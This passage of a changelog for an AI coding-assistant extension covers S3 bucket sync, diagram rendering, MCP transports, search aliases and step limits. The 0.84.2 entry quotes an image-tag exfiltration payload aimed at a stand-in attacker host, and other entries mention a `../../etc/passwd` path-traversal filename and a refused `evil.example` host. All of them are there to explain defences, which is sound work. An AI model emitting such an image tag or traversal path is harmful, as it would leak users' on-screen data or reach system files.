  already a folder stays one, and a flat file left over from before is removed after a successful
  write — both would load under one name and the search path would silently pick one.

  **On indexing, the simpler answer is the better one.** A multimodal embedding would need a second
  embedder and a second vector space, and §19 records what happens when vectors from different models
  mix: confident, plausible, wrong neighbours with no error anywhere. Describing the image and
  embedding the description avoids that — and the cleanest version builds no pipeline at all, because
  **the description belongs in the skill's own markdown**. There it is indexed by the machinery that
  already exists, found by `search_docs` for free, and read by anyone who opens the skill, including
  a colleague whose copy cannot render images.

  So: one embedding type, no image index, nothing to keep in sync.

  The cost is stated rather than hidden: a description is written once and the picture can change
  under it. That is why `alt` is required — something has to stay true when nobody refreshed the
  prose — and why the description is ordinary visible markdown, so it can be corrected.

  Sources go through the same path check as `read_file`, so the deny list and the workspace boundary
  apply; names are reduced to one safe segment; 2 MB and twelve pictures each, because a skill is an
  illustrated page and not an asset library.

## 0.95.1

### Patch Changes

- 1fdcfb6: Choosing Claude's colour no longer says "There is no claude role"

  Reported immediately after the colour shipped. The picker was there and the save refused it — a
  control that exists and cannot work, which is worse than one that is missing.

  **Colourable and assignable are not the same question**, and one guard was answering both. A colour
  marks _authorship_ and belongs to anything that can author a reply; a role is a _seat_ a model can
  be put in. Claude is the first thing that is one without being the other, and the colour handler
  was asking about seats.

  Only that handler changed. The four that configure a role still refuse anything that is not one —
  a "claude" role would be assignable and mean nothing, since nothing consults it.

## 0.95.0

### Minor Changes

- fbcf02c: Claude's colour can be set, and the Appearance tab has headings

  **There was nowhere to set Claude's colour.** The picker list is built from team roles and Claude
  is not one, so the colour existed and could not be changed — a setting that is present and
  unreachable, which is the same as absent. It has its own control now, beside the expert's.

  **The expert's description stopped claiming to be Claude.** It said "answers that came from Claude",
  which was true when Claude was the only thing that could hold the seat. It can now be a configured
  provider, and Claude has its own colour — so a description naming Claude there pointed at the wrong
  control.

  **And the tab has headings.** Reported as "all of them look like the same text": every control
  carried a label and nothing above them did, so a field label and the name of a whole section were
  typographically identical, leaving eight settings in one undifferentiated column. Theme, Colours,
  Specialists and Preview are now groups, and a heading is deliberately unlike the things it heads —
  smaller, spaced, separated by a rule — because one that looks the same is not a heading.

- e3c1696: Charts and diagrams can be asked for smaller

  Reported from the Node host: a chart filled the whole window, and asking the assistant for a
  smaller one got nowhere — because there was nothing to ask _for_. The request was that it work for
  every kind of picture, diagrams included.

  So `size` is one shared vocabulary rather than a field invented twice: `small` (an aside), `medium`
  (the ordinary case), `large` (worth studying), `full` (the whole width). A chart and a diagram
  asked for "small" get the same width, and the next kind of picture inherits it rather than adding
  a third spelling.

  **A word rather than a pixel count**, because the model cannot know how wide the panel is — a
  sidebar in the extension, most of a window in the browser, and the same 900 pixels is comfortable
  in one and absurd in the other. The word says what was meant; the panel decides what it is worth
  there.

  It caps, never stretches: a diagram narrower than its size is left alone rather than blown up.
  `full` is what everything did before, and is still the default, so nothing already drawn changes.

  The chart's own bug is fixed with it. Its drawing was `width: 100%` inside a card with no width of
  its own, so "how big is this chart" was answered entirely by how wide the panel happened to be. The
  cap is on the card, which bounds the title, legend and numbers table too — capping the drawing
  alone would have left those sticking out.

## 0.94.2

### Patch Changes

- An S3 endpoint keeps any path it carries

  Found while checking whether an existing connection would need editing: an endpoint written as
  `https://host/s3api` had its path **silently dropped**, producing `https://host/bucket/key` and a
  request to a route that was never going to answer.

  That is a real shape — an internal store behind a gateway that routes by path — and it failed in a
  way that looks exactly like the earlier subdomain problem, so it would have been easy to think the
  addressing fix had not worked. The path is kept now, for both addressing styles, and a trailing
  slash on the endpoint does not double up with the bucket segment.

## 0.94.1

### Patch Changes

- An internal S3 endpoint is addressed the way it expects

  Reported from real use: listing a bucket failed with "the host could not be resolved", and the
  pattern that works in that office is `https://<endpoint>/<bucket>/<key>`.

  The client was building `<bucket>.s3.<region>.amazonaws.com` — the bucket prepended as a subdomain,
  which is virtual-host style — and asking the network to resolve a name it had never heard of. Path
  style was supported all along, behind a checkbox nobody had a reason to suspect.

  So the default now follows what the endpoint **is**. An address that is not AWS would need wildcard
  DNS and a wildcard certificate for every bucket to serve virtual-host style, which internal
  deployments do not have; AWS itself, including a VPC endpoint, keeps virtual-host style because
  that is what it is built for. The checkbox still wins when it is ticked either way — "almost never"
  is not never, and a rule with no escape is a guess nobody can correct.

  The match is on the host ending in `amazonaws.com`, not a substring, so `notamazonaws.com` and
  `amazonaws.com.internal.example` are both treated as internal.

## 0.94.0

### Minor Changes

- ffbbb4d: Claude is named and coloured as Claude, and the extension honours your proxy

  **"Informed by expert" now says "informed by claude"** when the Claude command line answered.
  `consultationFromToolCall` returned the _seat_ rather than the answerer, which was right when there
  was one expert and is not any more: the expert seat can be held by a configured provider, reached
  through `ask_agent`, and a reply from that was labelled identically to one from Claude.

  `ask_claude` and the legacy `ask_expert` are the command line and nothing else — the tool is only
  registered when the CLI is runnable — so this is the one case where the answerer is known by name.
  Old stored transcripts relabel with it, correctly, because those calls were the CLI too.

  **And Claude has its own colour.** It shared the expert's coral, so a consultation answered by
  Claude and one answered by a configured profile were painted the same — which is exactly what this
  colour family exists to prevent, since it marks authorship. Configurable like every other, in
  Appearance.

  **The extension now honours `HTTPS_PROXY`.** It was constructing its HTTP client with no proxy
  support at all, so on a corporate network anything not reachable directly failed — reported against
  S3 as "the host could not be resolved", from a machine where nothing external resolves without the
  proxy. The Node host has had this since it was written; the extension simply never did.

  Not a widening: `proxyForUrl` returns nothing for loopback and obeys `NO_PROXY`. If you have
  `HTTPS_PROXY` set and an internal gateway that should be reached directly, list it in `NO_PROXY` —
  the same variable every other tool on that machine already needs.

### Patch Changes

- 6341a18: Attachments on a queued message are no longer lost

  Reported from real use. A message typed while a turn is running is queued host-side and folded in
  at the next safe point — but the queue held **only text**, and the composer dropped the images
  before they ever left the panel. So the words arrived, the screenshot they were about did not, and
  the model was asked about something it had never been shown. Nothing on screen said so, which makes
  it read as the model ignoring the attachment.

  The queue carries them now, on both paths: folded in mid-turn, and the leftover case where a turn
  ended before reaching a safe point. That second one mattered more than it looks — there is no
  visible seam there, so the loss would be even harder to notice.

  The **same vision check** applies as on the ordinary path: a queued image for a model that does not
  accept them is reported rather than sent, instead of failing somewhere much further along. And the
  queued row in the composer now says `[1 image]`, so what is waiting is visible rather than implied.

## 0.93.1

### Patch Changes

- "fetch failed" from an S3 bucket now says what actually failed

  Reported from real use: adding a bucket and asking for a listing failed with `fetch failed`.

  That is undici's wrapper for **every** transport failure, with the real reason on `.cause` and
  sometimes nested twice — so an untrusted corporate root, a proxy that was not used, a host that
  does not resolve and a refused connection all arrive looking identical, and none of them is
  actionable. §19 records this exact trap for the gateway, where `describeTlsError` was written to
  walk that chain; the S3 client simply was not using it.

  It is now, and the host is named too, because "the host could not be resolved" is only useful
  alongside _which_ host it tried. So instead of `fetch failed` you get one of:

      Could not reach reports.s3.eu-west-1.amazonaws.com: the host could not be resolved.
      Could not reach reports.s3.eu-west-1.amazonaws.com: the connection was refused.
      Could not reach reports.s3.eu-west-1.amazonaws.com: the server certificate could not be
        verified. If your network intercepts TLS, add the corporate root CA (caFile, or
        NODE_EXTRA_CA_CERTS).

  The original error is kept as `cause`, so nothing is lost on the way.

## 0.93.0

### Minor Changes

- Several bucket folders, not one

  Asked for directly: a bucket folder should work the way "Also read skills from" already does. So
  both skills and Python tools take a **list** of bucket folders rather than a single one, added and
  removed in the panel, read in the order shown.

  That maps onto the split the local folders have had all along — any number of places skills are
  read from, and one place new ones are saved. **At most one folder can be the publish target**, and
  ticking it unticks the rest, because two folders both receiving new skills makes "where did that
  one go" unanswerable. Python tools have no publish target at all: a tool is written here and
  approved here.

  Each folder mirrors to its own place on disk, keyed by connection _and_ prefix, so two sources
  never write over each other — which would otherwise leave only the skills of whichever synced last,
  silently.

  A sync now attempts every folder and reports each on its own line. One with a stale key does not
  stop the others: somebody with two sources and one problem should still get the working one, which
  is the rule `resolveS3` already follows for connections.

  Deleting a connection drops every folder pointing at it, rather than leaving one behind. A folder
  left would not merely stop working — its already-synced files stay on disk and keep being loaded,
  so the skills would still be there with nothing to say where they came from or why they had stopped
  changing.

## 0.92.0

### Minor Changes

- Keep skills and Python tools in an S3 bucket, and reach any bucket from the chat

  **Settings → Skills** manages the buckets: name, region, access key, secret (write-only, so a blank
  box means "unchanged" rather than "clear"), an optional endpoint for an internal address, path-style
  addressing for non-AWS endpoints, a prefix everything is confined to, and a read-only switch.

  The list is shared. **Settings → Python** picks from the same connections rather than keeping its
  own — one bucket and key edited in two places is the drift this project has paid for more than any
  other defect — and the Python tab offers only the picker, not the editor.

  Pointing skills at a folder copies the `.md` files down and adds that folder to the skill search
  path as one more read-only source. Nothing downstream learns that S3 exists: the loader, the
  watcher, the tab, team publishing and the documentation index all see a folder, which is why
  **indexing stays exactly as configured**. Writing a skill publishes it back up when the connection
  allows it; if the bucket is unreachable the file is still written here and the result says the copy
  did not go up, rather than losing the skill.

  Python tools work the same way with one difference that is not a detail: **a downloaded `.py` is
  not run until it is approved with its source shown**. The hash-pinned registry (§13) refuses
  anything else. A bucket is how a tool reaches a machine, not a reason to trust it — otherwise
  anyone with write access to it would be running code as you on every machine that syncs.

  The local folder is `<storageDir>/s3/<connection>/<kind>-<prefix digest>`, and the panel states it:
  a folder people cannot find is one they cannot inspect when a skill fails to appear.

  **Four tools for any configured bucket** — `s3_list_files`, `s3_read_file`, `s3_download_file`,
  `s3_upload_file` — each taking a `connection` name, so extra buckets can be kept around and used ad
  hoc without reconfiguring anything. The name may be omitted when only one is set up. With several,
  a missing name is refused **with the list** rather than resolved to the first: reading the wrong
  bucket is merely wrong, and uploading to it cannot be undone from here.

  Signed with hand-written SigV4 through core's one `HttpClient`, verified against AWS's published
  worked example. No vendor SDK, so TLS, proxies and the corporate CA stay configured in the single
  place §10 requires.

## 0.91.0

### Minor Changes

- A skills search widens through the alias list

  Asked for directly: if a skill is not found in the first alias, try the next. Until now only the
  first was ever searched — `skillAliases(config)[0]` — so the extra names the panel had just learned
  to accept did nothing at all for skills.

  The list is ordered most-specific-first, so this is "prefer the nearest circle, widen only when it
  has nothing": a squad, then a department, then everyone. Stopped at the first that answers rather
  than merged, because merging would put a stranger's skill in competition with your own squad's on
  raw score and the ordering would stop meaning anything.

  **What it deliberately does not do is judge relevance.** A nearest-neighbour search returns its
  neighbours whether or not they are any good, so "empty" here means _the alias holds nothing_ — an
  agreed name nobody has published to yet, which is the case actually worth widening past — and not
  "my squad has nothing on this subject". Falling through on a low score would need a threshold on
  embedding distance, which is not comparable between models and would silently prefer a stranger's
  answer to the squad's own.

  - An alias that does not exist yet is stepped over rather than failing the search.
  - If **every** alias errors, that error is reported. "Nobody has written one" for a cluster that is
    unreachable would send somebody off to write a skill when the fix is a connection.
  - When the search widened, the result says so — which circle answered is ground truth about where
    the knowledge lives, and a skill from the whole company is not a statement about how this team
    works. On the ordinary path it would be noise, so it is absent.

  **Collision detection walks the list the other way, on purpose.** "Is this name taken" is a
  question about the whole pool, so it checks every alias and deduplicates; stopping at the first
  squad with any skills would answer "no collision" while a colleague one circle out owns that exact
  name. Same corpus, different question, different traversal.

  `search_codebase` is deliberately unchanged: there the model names the scope it wants, and
  answering a request for your squad's code with everyone's would be a different thing than asked
  for.

  Found while wiring it: the bridge declared its own copy of the team-skills option shape, and the
  copy had already fallen behind. It uses the real type now.

## 0.90.0

### Minor Changes

- The step count restarts when you say something

  Requested in those terms: the count should reset when there is a user interaction in between.

  **The cap counts work done unattended.** It is there to stop a model looping on something it cannot
  get right while nobody is watching. Somebody typing mid-turn is direct evidence that this is not
  that situation — they are watching, and they have just changed what the work is. Charging the new
  instruction for the twenty steps spent before it was given counts the wrong thing, and lands as
  "stopped after 25 steps" immediately after you asked for something different.

  - A message typed while the turn is running gives it the full allowance again. This cannot be
    gamed: the model has no way to produce a user message, so every reset costs a person a keystroke.
  - An **answered** `ask_user_form` does the same, bounded at five per turn — there the _model_
    chooses when to ask, and unbounded it could hold a turn open indefinitely by asking again
    whenever it ran low.
  - A **dismissed** form does not. Declining to answer is not somebody redirecting the work, and
    treating it as such would hand a fresh budget to a dialog nobody filled in — the unattended case
    wearing the costume of the attended one.

  The message now says "after 25 steps **since your last message**", which is what it has always
  counted and now visibly so.

## 0.89.0

### Minor Changes

- Several aliases, set from the panel instead of by hand

  The schema has taken a list of aliases for a while — an index can belong to a squad, a department
  and everyone at once, and each is a level of sharing — but there was no way to enter one. Both
  panels had a single box. A mechanism nothing can reach is the same as absent, which this project
  has now shipped four times.

  - **Settings → Search** takes a list of codebase aliases, comma-separated, most specific first.
  - **Skills → Team** takes the same for the shared skills pool.
  - The first is the one a search uses when it is not told which, so the order is an answer and is
    kept as typed rather than sorted.
  - Configs written before this show up as a one-name list; `rag/aliases.ts` merges both spellings
    and is the only place that knows how they fit together, so the panel and the search cannot
    disagree about which circle is the default.

  **Two bugs found while wiring it, both pre-existing:**

  Saving the embedder **erased the shared skills alias.** `ConfigManager` merges a patch shallowly,
  so naming `embedder` replaces the whole block — and the handler rebuilt it from the indexing
  panel's own fields, silently dropping what the Skills tab had written there. Proved against a real
  ConfigManager before fixing. The block is carried forward now, and clearing a field is said
  explicitly rather than expressed as an omission, because those two stopped being the same thing.

  The alias reached the host through a **conditional spread**, which slips past excess-property
  checking — so a field renamed in the protocol kept compiling while going nowhere.

  **And a line in the MCP server log saying what is about to be sent** — the URL, the protocol, and
  the header **names**, never their values. Written for a report this could not otherwise answer: a
  remote server replying "double check your token or domain" while the configuration plainly held a
  token. Four different fixes hide behind that one message — the header was never sent, sent empty,
  sent under a name the server does not read, or sent over the wrong protocol — and nothing told
  them apart from outside. The line is safe to paste into a bug report.

## 0.88.0

### Minor Changes

- A remote MCP server can say which HTTP protocol it speaks

  Reported from real use: an HTTP MCP server taking Jira and Confluence tokens as headers, working
  in another client and answering 401 here.

  **`type` was not in the schema, and zod strips what it does not declare.** A config pasted from
  another client saying `"type": "sse"` parsed happily, lost that word, and was then driven with
  Streamable HTTP — the only HTTP transport that existed here. §11 requires a pasted config to work
  unchanged, and this is the field that decides whether it works at all. Confirmed by parsing one:
  the headers survived, the protocol did not.

  - `type` is now `sse`, `streamable-http`, or `http`, kept as written and obeyed. An unknown value
    is refused rather than ignored, so a typo is visible instead of silently becoming a guess.
  - **SSE is implemented**, using the SDK's own transport. Superseded by Streamable HTTP but widely
    deployed, which §11 already said.
  - Where nothing is declared, Streamable HTTP is tried and **SSE is the fallback** — the order the
    specification recommends — so an undeclared server finds its own protocol instead of failing.
    A declared `type` is never second-guessed: somebody who wrote it down should be told their
    server is not answering, not have another protocol tried behind their back.
  - The URL is deliberately not used to guess. Streamable HTTP endpoints are served at paths
    containing `sse` often enough, and a wrong guess fails in an authentication-shaped way that
    sends people to check a token that was never the problem.
  - Editing a server in the MCP tab keeps `type`, like `disabled` and `disabledTools` — the form has
    no control for it, and a save about a timeout must not turn a declared server back into a guess.

  Configured headers reach the wire on both transports, including the SSE stream's own long-lived
  GET — checked against the SDK rather than assumed, since that GET opening unauthenticated while
  the POSTs carry the token is the classic version of this bug.

## 0.87.1

### Patch Changes

- Search no longer breaks until you reload the window

  Reported from real use: `search_files` failing with `rg.exe ENOENT`, intermittently, and working
  again later.

  **The path to ripgrep was resolved once at activation, with a comment saying the answer could not
  change while running.** It can. A VS Code extension lives in a version-stamped folder, and
  installing a newer build writes a new one, marks the old in the extensions directory's `.obsolete`
  file and deletes it — while the extension host that resolved an absolute path into it carries on.
  `existsSync` passed at activation, so nothing noticed until `spawn` returned ENOENT. Confirmed on a
  real install, where five older versions were listed as obsolete and each had carried its own copy.
  That is the "sometimes": it needs an update to land mid-session, and a reload hides the evidence.

  The host is asked per turn now — the same shape as `sessionEnv` beside it — and re-resolves when
  its answer stops existing, including from a newer install of the extension alongside it, because
  the working binary is in a folder with a different name. A still-valid answer costs one stat.

  And if it genuinely cannot be found, the message says so in those terms and names the reload that
  fixes it, instead of `spawn rg.exe ENOENT`.

## 0.87.0

### Minor Changes

- Several aliases per index, and a declared host is taken as declared

  **`--public-url` was refused by the server that printed it.** Reported from JupyterHub:
  `Host "jupyterhub-public-url" is not the one this server answers to`. `reachableHosts` appends this
  process's port to any declared name without one, so `hub` became `hub:64096` — while the browser
  sent `Host: hub`, because the page is https on 443 and a default port is not written.

  Appending a _local_ port to a name that exists **because a proxy is in front** is a guess, and it is
  wrong in exactly the case the flag is for: the port the browser used is the proxy's. A declared name
  is now accepted as declared _and_ with the local port, so it works either way. Nothing else is
  widened — these are names the operator typed, and a foreign host is still refused. Verified against
  a running server: the proxy's headers get 200, loopback still works, `evil.example` still gets 403.

  **An index may now carry several aliases**, which is what makes levels of sharing possible rather
  than one pool. The same codebase index can answer to `my-squad`, `platform-team` and `everyone`, and
  searching one reaches exactly the people who attached it. With a single name there is one circle and
  you are either in it or out.

  - `embedder.indexAliases` and `embedder.skillsAliases` are lists; the singular keys still work and
    are read _through_ `rag/aliases.ts` with them, so the two spellings cannot drift.
  - Order is meaningful: the first is the default, and is what `scope: "team"` resolves to — so a
    single-alias install behaves exactly as it did before.
  - `search_codebase`'s `scope` takes an alias name. An unrecognised one is **reported with the list
    of those that exist**, never resolved to the nearest match: landing on a different circle would
    show somebody a group they are not in, which is the one failure this cannot have.
  - Attaching is idempotent, so an index built before a circle existed picks that name up on its next
    run, and the attach-in-place button applies every configured name.

## 0.86.0

### Minor Changes

- Diagrams take bold, monospace and a text size

  Asked for directly. Before this the title was semi-bold, nothing else was, and there was one font
  family throughout.

  - **`emphasis: "bold"`** on a node, for the one or two boxes a diagram is really about.
  - **`font: "mono"`**, for a label that _is_ an identifier — a path, a function, a table, an
    endpoint — where proportional text reads as prose.
  - **`textSize`** — small, normal, large or xlarge — on a node for one box, or on the diagram for
    all of them. So "make that box bigger" and "the whole thing is too small to read" both work, and
    a node still overrides the diagram.

  **All three are named rather than free values, and that is the load-bearing part.** A box is
  measured by counting characters against a per-character advance, because the layout runs where no
  text can be measured. A face or a size this cannot measure is one measured with the wrong number —
  and being wrong there does not degrade gracefully, it puts the last word through the wall, which is
  the bug the wrapping was just fixed to prevent. So each face carries its own advance (bold is wider
  than regular; a monospaced face advances the same for an `i` as for a `W`) and each size scales the
  advance, the line height and the wrap threshold together.

  The threshold scales too, deliberately: asking for bigger text and getting a tall thin column of
  the same width is not what anybody means by bigger.

  The monospaced stack ends in the generic `monospace` keyword, since the SVG renders inside an
  `<img>` and can only use what is installed on the machine looking at it — every face listed
  advances closely enough that the estimate holds whichever one wins.

  The sizes travel with each node to the renderer rather than being recomputed there from a scale:
  the measurement used them, and a renderer that worked them out again could disagree by a rounding.

## 0.85.1

### Patch Changes

- Long labels wrap instead of running off the edge of the diagram

  Reported from real use: words chopped at the edge of the image.

  The box width was `Math.min(MAX_WIDTH, …)` — a **clamp**, not a threshold. So a label longer than
  about twenty-seven characters got a box narrower than its own text, and since SVG text does not
  wrap, the words ran out of the box and off the canvas. The wider the label, the further off.

  The instinct that it needed a bigger canvas is understandable and would not have fixed it: a box is
  sized from its label and knows nothing about the canvas, so a larger canvas would have produced the
  same clipped box with more space around it.

  Now the threshold is where wrapping _begins_. A long label breaks across lines on word boundaries,
  the box grows to hold them, the rank grows to hold the box and the canvas grows to hold the rank —
  so nothing can be drawn outside the picture. A single word longer than a line is cut rather than
  allowed to overflow: a hyphen would be a guess at where the word divides, and a word that long is
  nearly always an identifier. Notes wrap on the same rule at their own size.

  The per-character estimate also errs upwards now. There are no font metrics where the layout runs,
  so a guess that is slightly too wide leaves a little air inside a box, while one that is slightly
  too narrow puts the last word through the wall.

  `diagram.test.ts` asserts the property directly — every line must fit the usable width of the box
  it is drawn in — rather than any particular size.

## 0.85.0

### Minor Changes

- Diagrams take a legend, and can be saved as SVG or PNG

  **A legend, written by the model rather than derived.** A tone means whatever the diagram is using
  it to mean — `info` is an external system in one drawing and a cached path in the next, `warning`
  is a retry here and a manual step there. Generating "blue = info" from the tones in use would be a
  key explaining the palette instead of the picture, and a reader who wanted that did not need a key.
  So an entry carries the appearance and the meaning together, and whoever chose the appearance says
  what it was for.

  Entries sit under the drawing, wrap onto further rows, and widen the canvas rather than being cut
  off — an explanation cut in half explains nothing, and the reader cannot tell it was cut. The
  swatches go through the same painter the boxes do, so a key can never drift from what it explains.

  **Save SVG and Save PNG** beside the existing Copy SVG. The SVG is offered first and is the better
  artifact: it is vector, so it stays sharp at any size and in any document. The PNG is rasterised
  through a canvas at twice the drawn size, for the places that cannot take an SVG — and if a host
  refuses to produce one, that is said rather than silently doing nothing.

  The filename comes from the title, flattened: model-authored text must not be able to steer where a
  file lands, so anything that is not a letter or a digit becomes a hyphen and the length is capped.
  `../../etc/passwd` becomes `etc-passwd`.

## 0.84.3

### Patch Changes

- Diagrams are legible: the theme colours never reached the SVG

  Reported with a screenshot — labels invisible against a dark panel, **no arrows at all**, and box
  fills that barely showed. One cause for all three.

  The palette was passed `var(--vscode-foreground)` and friends straight from the theme, and **a CSS
  custom property does not reach an SVG loaded through `<img>`**: that document has its own root and
  inherits nothing from the page. An invalid attribute value is not an error in SVG, it is a
  fallback — `fill` becomes black and `stroke` becomes `none`. So the text went black on black and
  the arrows were never painted. Nothing threw, nothing logged, every test passed.

  - **Colours are resolved before they are used.** `getComputedStyle` on a hidden probe resolves a
    `var()` chain and its fallbacks, so the browser does the work rather than this code
    re-implementing the cascade — and the _result_ is checked, not the input. Anything that is not
    `rgb(…)` or hex becomes a real fallback colour, so a renderer that cannot resolve variables
    draws a readable diagram instead of an invisible one.
  - **Tints are an opacity attribute, not eight-digit hex.** A resolved accent arrives as `rgb(…)`,
    and `rgb(…)1f` is not a colour — it is another invalid value painting another default.
  - **`isDark` understands `rgb(…)`**, which is what a resolved colour actually is. It was reading
    hex only, so a dark theme got the pale tints meant for a light one.
  - **Arrows take the description colour rather than the widget border**, which is meant to be
    barely visible and was the wrong choice for the lines carrying the meaning.

## 0.84.2

### Patch Changes

- Diagrams render in the extension: the webview blocked every image

  Reported with a screenshot: the diagram entry appeared — title, note, Copy SVG — and the picture
  itself was a broken-image glyph. The webview's content security policy said `img-src 'none'`, so
  nothing could load at all.

  That setting was there for a real reason, and it is the reason to be careful changing it: the
  classic exfiltration trick is model output containing `<img src="https://evil.example/?d=…">`,
  which sends whatever is on screen to whoever wrote it purely as a side effect of rendering.

  It is now `img-src data:` — narrower than it sounds. **A `data:` URI makes no request**, so there
  is nowhere for anything to be sent and the hole `'none'` was closing stays closed. Not `'self'`,
  not `https:`, no scheme that could be fetched. An SVG loaded through `<img>` also cannot run
  script whatever it contains, and the markup is generated in core from a validated graph with every
  label escaped — so this is the second line of defence rather than the first.

  The policy had no test of any kind, which is how one directive came to be unchangeable with
  confidence. `webview/csp.test.ts` now pins all of it, and states the image rule as a prohibition
  rather than a value: `img-src` may never gain `http:`, `https:`, `blob:`, `*` or `'self'`.
  Verified by planting `https:` and watching it fail.

## 0.84.1

### Patch Changes

- A diagram drawn during a turn now appears during that turn

  Reported immediately: `show_diagram` ran, the tool row showed a tick, the assistant described what
  it had drawn — and there was no diagram. It rendered as an ordinary collapsed tool block.

  The derivation existed and the **live path did not**, so the picture would only have appeared after
  reopening the task. That is the identical failure the chart feature had, recorded in CLAUDE.md in
  those words: the transcript derived it and the live path did not. Two places deciding one thing,
  and only one of them updated.

  `diagrams/liveRender.test.ts` reads `bridge.ts` and fails if either half goes missing — the posting
  or the suppression that stops the picture being drawn underneath a tool row. What was wrong was a
  _missing call_, which no test of the function that works can see, which is exactly why the suite
  was green while the feature was not.

## 0.84.0

### Minor Changes

- `show_diagram` — draw a flow chart, an architecture sketch or a state machine

  Requested directly. The model describes a **graph** — nodes with ids and labels, edges between
  them — and the layout is worked out here.

  **Why the model does not write the SVG**, which is the decision the rest follows from:

  - _Layout._ Models place boxes badly: overlapping shapes, edges crossing their own nodes,
    coordinates that drift as the diagram grows. Describing what connects to what is a modelling
    question and a model is good at it; deciding where things go is arithmetic.
  - _Safety._ Model-authored SVG is model-authored markup, and SVG carries script. Generated from a
    validated graph, the only model-supplied strings in the output are labels, and labels are
    escaped. It is still rendered through an `<img>`, where an SVG cannot run script whatever it
    contains — the same property the guide's diagrams already rely on.

  **Colour and icons, so it can draw something worth looking at.** Nodes take a `tone`
  (`success`, `danger`, `warning`, `info`, `accent`, `muted`) and an `icon` from a closed set —
  service, database, user, file, cloud, lock, clock, queue, code, mail, check, cross, warning, gear.

  Tones are _named_, never hex: a model picking `#3b82f6` picks something that may be invisible on
  somebody's background and different in the next diagram, while a tone is resolved against the live
  theme so the same spec reads in light and dark. The fill is a tint and the outline carries the hue
  at full strength — six saturated boxes is a warning label, not a diagram. Icons are paths drawn
  here rather than a font (a dependency and a fetch) or emoji (platform-dependent, and toy-looking in
  a technical drawing).

  Shapes carry their conventional meanings — round for start and end, diamond for a decision,
  cylinder for a store. Loops are drawn round the outside rather than back through everything
  between their ends; a cycle is ranked by excluding the backward edges, which is what stops a
  layered layout recursing for ever.

  The SVG is vector, so it stays sharp at any size, and **Copy SVG** puts it on the clipboard for a
  document or a slide. In a written report a diagram becomes its list of connections, for the same
  reason a chart becomes a table there: the picture is unavailable and the content is what mattered.

## 0.83.0

### Minor Changes

- `excel_write_range` — write values and formulas into the workbook you have open

  The Office tools were read-and-diagnose only. That answered "why is this cell wrong" and had no
  answer at all for "put some dummy data in and show me a VLOOKUP" — the only route was writing a VBA
  module and running it, which is two approvals, a macro left behind in the workbook, and a Trust
  Center setting most people do not have switched on.

  Give it a starting cell and rows of equal width. A string beginning with `=` is written as a
  formula and Excel calculates it; anything else stays a plain value, so one property covers both and
  the caller never has to say which it meant.

  - **`edit`, always asks, never available to a schedule.** It changes work somebody has not saved,
    and there is no undo this product owns.
  - **The approval is a diff, not a description** (invariant 8): what is in those cells _now_, read
    live from the workbook, beside what would replace them. What people need protecting from here is
    not a wrong formula — it is the row of data they had forgotten was underneath.
  - **Computed results are read back and reported.** A formula landing as `#N/A` or `#REF!` looks
    like success otherwise, and the error sits in the sheet unnoticed.
  - **The whole block goes in one assignment.** Reading 400 cells one at a time measured 315× slower
    than the array property and ran past the timeout; writing has exactly the same shape.
  - **The workbook is left unsaved**, exactly as `excel_write_macro` does, so closing without saving
    is the escape hatch from a bad write.

  Extension only — the Node host declares no Office support, so nothing here reaches it.

## 0.82.6

### Patch Changes

- Refreshing the mail index always says what happened

  Reported from real use: clicking **Refresh that window** did nothing at all — no progress bar, no
  message. Two of the three guards in the handler returned in silence.

  The likeliest of them is `mailBusy`, which fires exactly when the automatic sync timer happens to
  be mid-run — invisible from the tab, so the button simply appears dead. The Outlook availability
  check was silent too, and it now distinguishes _switched off in Settings_ from _not available on
  this host_, because those are different things to fix.

  A control somebody just pressed must answer. It matters more than usual here: the user was chasing
  messages missing from the index, and a silent button removed the one clue that would have told them
  why nothing was happening.

## 0.82.5

### Patch Changes

- `ask_expert` is now `ask_claude`, and Test Connection reports instead of spinning

  **Two doors to "the expert", and only one honoured the seat.** Reported from real use: with a
  profile assigned to the expert seat and the Claude command line still enabled, `ask_expert` was
  registered regardless — it always spawns Claude, whatever the Agents tab says. The model reached
  for the obvious name and the work went to Claude, silently, against the user's configuration.

  A name is all the model has to choose between them, so the name now says which is which:
  `ask_agent` takes a role and answers from whoever holds that seat; `ask_claude` is the command
  line. Calls stored under the old name are still attributed, or every saved transcript would
  quietly lose its labels.

  **Test Connection could not fail, so it could not report.** Reported on the Node host: the button
  sat on "Testing…" against a gateway that answered chat completions perfectly well — proved by
  invoking a LangChain client against the same URL and headers. Two faults, both ours:

  - `testConnection` took an optional `AbortSignal` and the one caller never passed one, so there was
    no deadline anywhere. It now owns a 20s bound of its own, composed with the caller's signal
    rather than replacing it, because "the caller must remember" is how it came to be missing.
  - A gateway that publishes no `/models` was reported as a red failure, with a comment beside the
    code saying this case was normal. §9 has said since Phase 6 that the dropdown must never be a
    hard dependency. It is a **note** now, and the detail carries the HTTP status without asserting
    a cause — a refused catalogue says nothing certain about whether chat works.

## 0.82.4

### Patch Changes

- A consultation routed through the dispatcher is attributed to the role that answered

  Reported from real use: working a plan, the librarian's step arrived labelled "informed by
  reviewer" — the reviewer's name over the librarian's words.

  The model had called `call_tool({name: 'ask_agent', arguments: {role: 'librarian'}})`. The agent
  loop fires `onToolCall` with the **raw** call and unwraps the dispatcher only later, inside
  `prepareToolCall`, so `consultationFromToolCall` saw the name `call_tool`, recognised nothing, and
  returned `undefined` — leaving the caller's `informedBy` holding whatever the previous step had put
  there.

  A stale label is not a missing one. The chat names and colours that role, and a colour reads as a
  fact about who did the work; misattribution is worse than no attribution, which is the entire
  reason the attribution exists.

  Unwrapped in the derivation rather than at `onToolCall`, because the stored history holds the raw
  call too — fixing only the loop would have corrected the live chat and left a reopened task still
  lying. `chartFromToolCall` goes through the same helper: a chart drawn through the dispatcher would
  otherwise render as nothing, which this project has already had once by another road.

## 0.82.3

### Patch Changes

- Ask the user for documentation instead of guessing at an unfamiliar API

  Requested from real use with a model whose training predates the libraries in front of it. The
  failure this addresses is not the assistant refusing to answer — it is answering anyway, from a
  remembered version of an API, which produces code that looks correct and fails against the version
  actually installed. The user very often has the page open.

  It is phrased as a thing to do rather than a permission: a model that is unsure is already
  reluctant to interrupt, and "you may ask" reads as "prefer not to". It is also told to check the
  workspace first — the imports and existing calls here are evidence about the installed version, and
  a skill may already describe it.

## 0.82.2

### Patch Changes

- The plan tools are advertised, not hidden behind the dispatcher

  Reported from real use: in agent team mode the assistant tried to set the plan, could not, and
  wrote it into a file instead — which looks like progress and is not. Nothing reads that file, the
  progress panel stays empty, and the user approved nothing. They had to stop it and explain.

  The cause was ours. Agent team mode opens by telling the model to propose the expert's plan with
  `update_plan`. Both plan tools followed the dispatcher, which is on by default, so that tool was
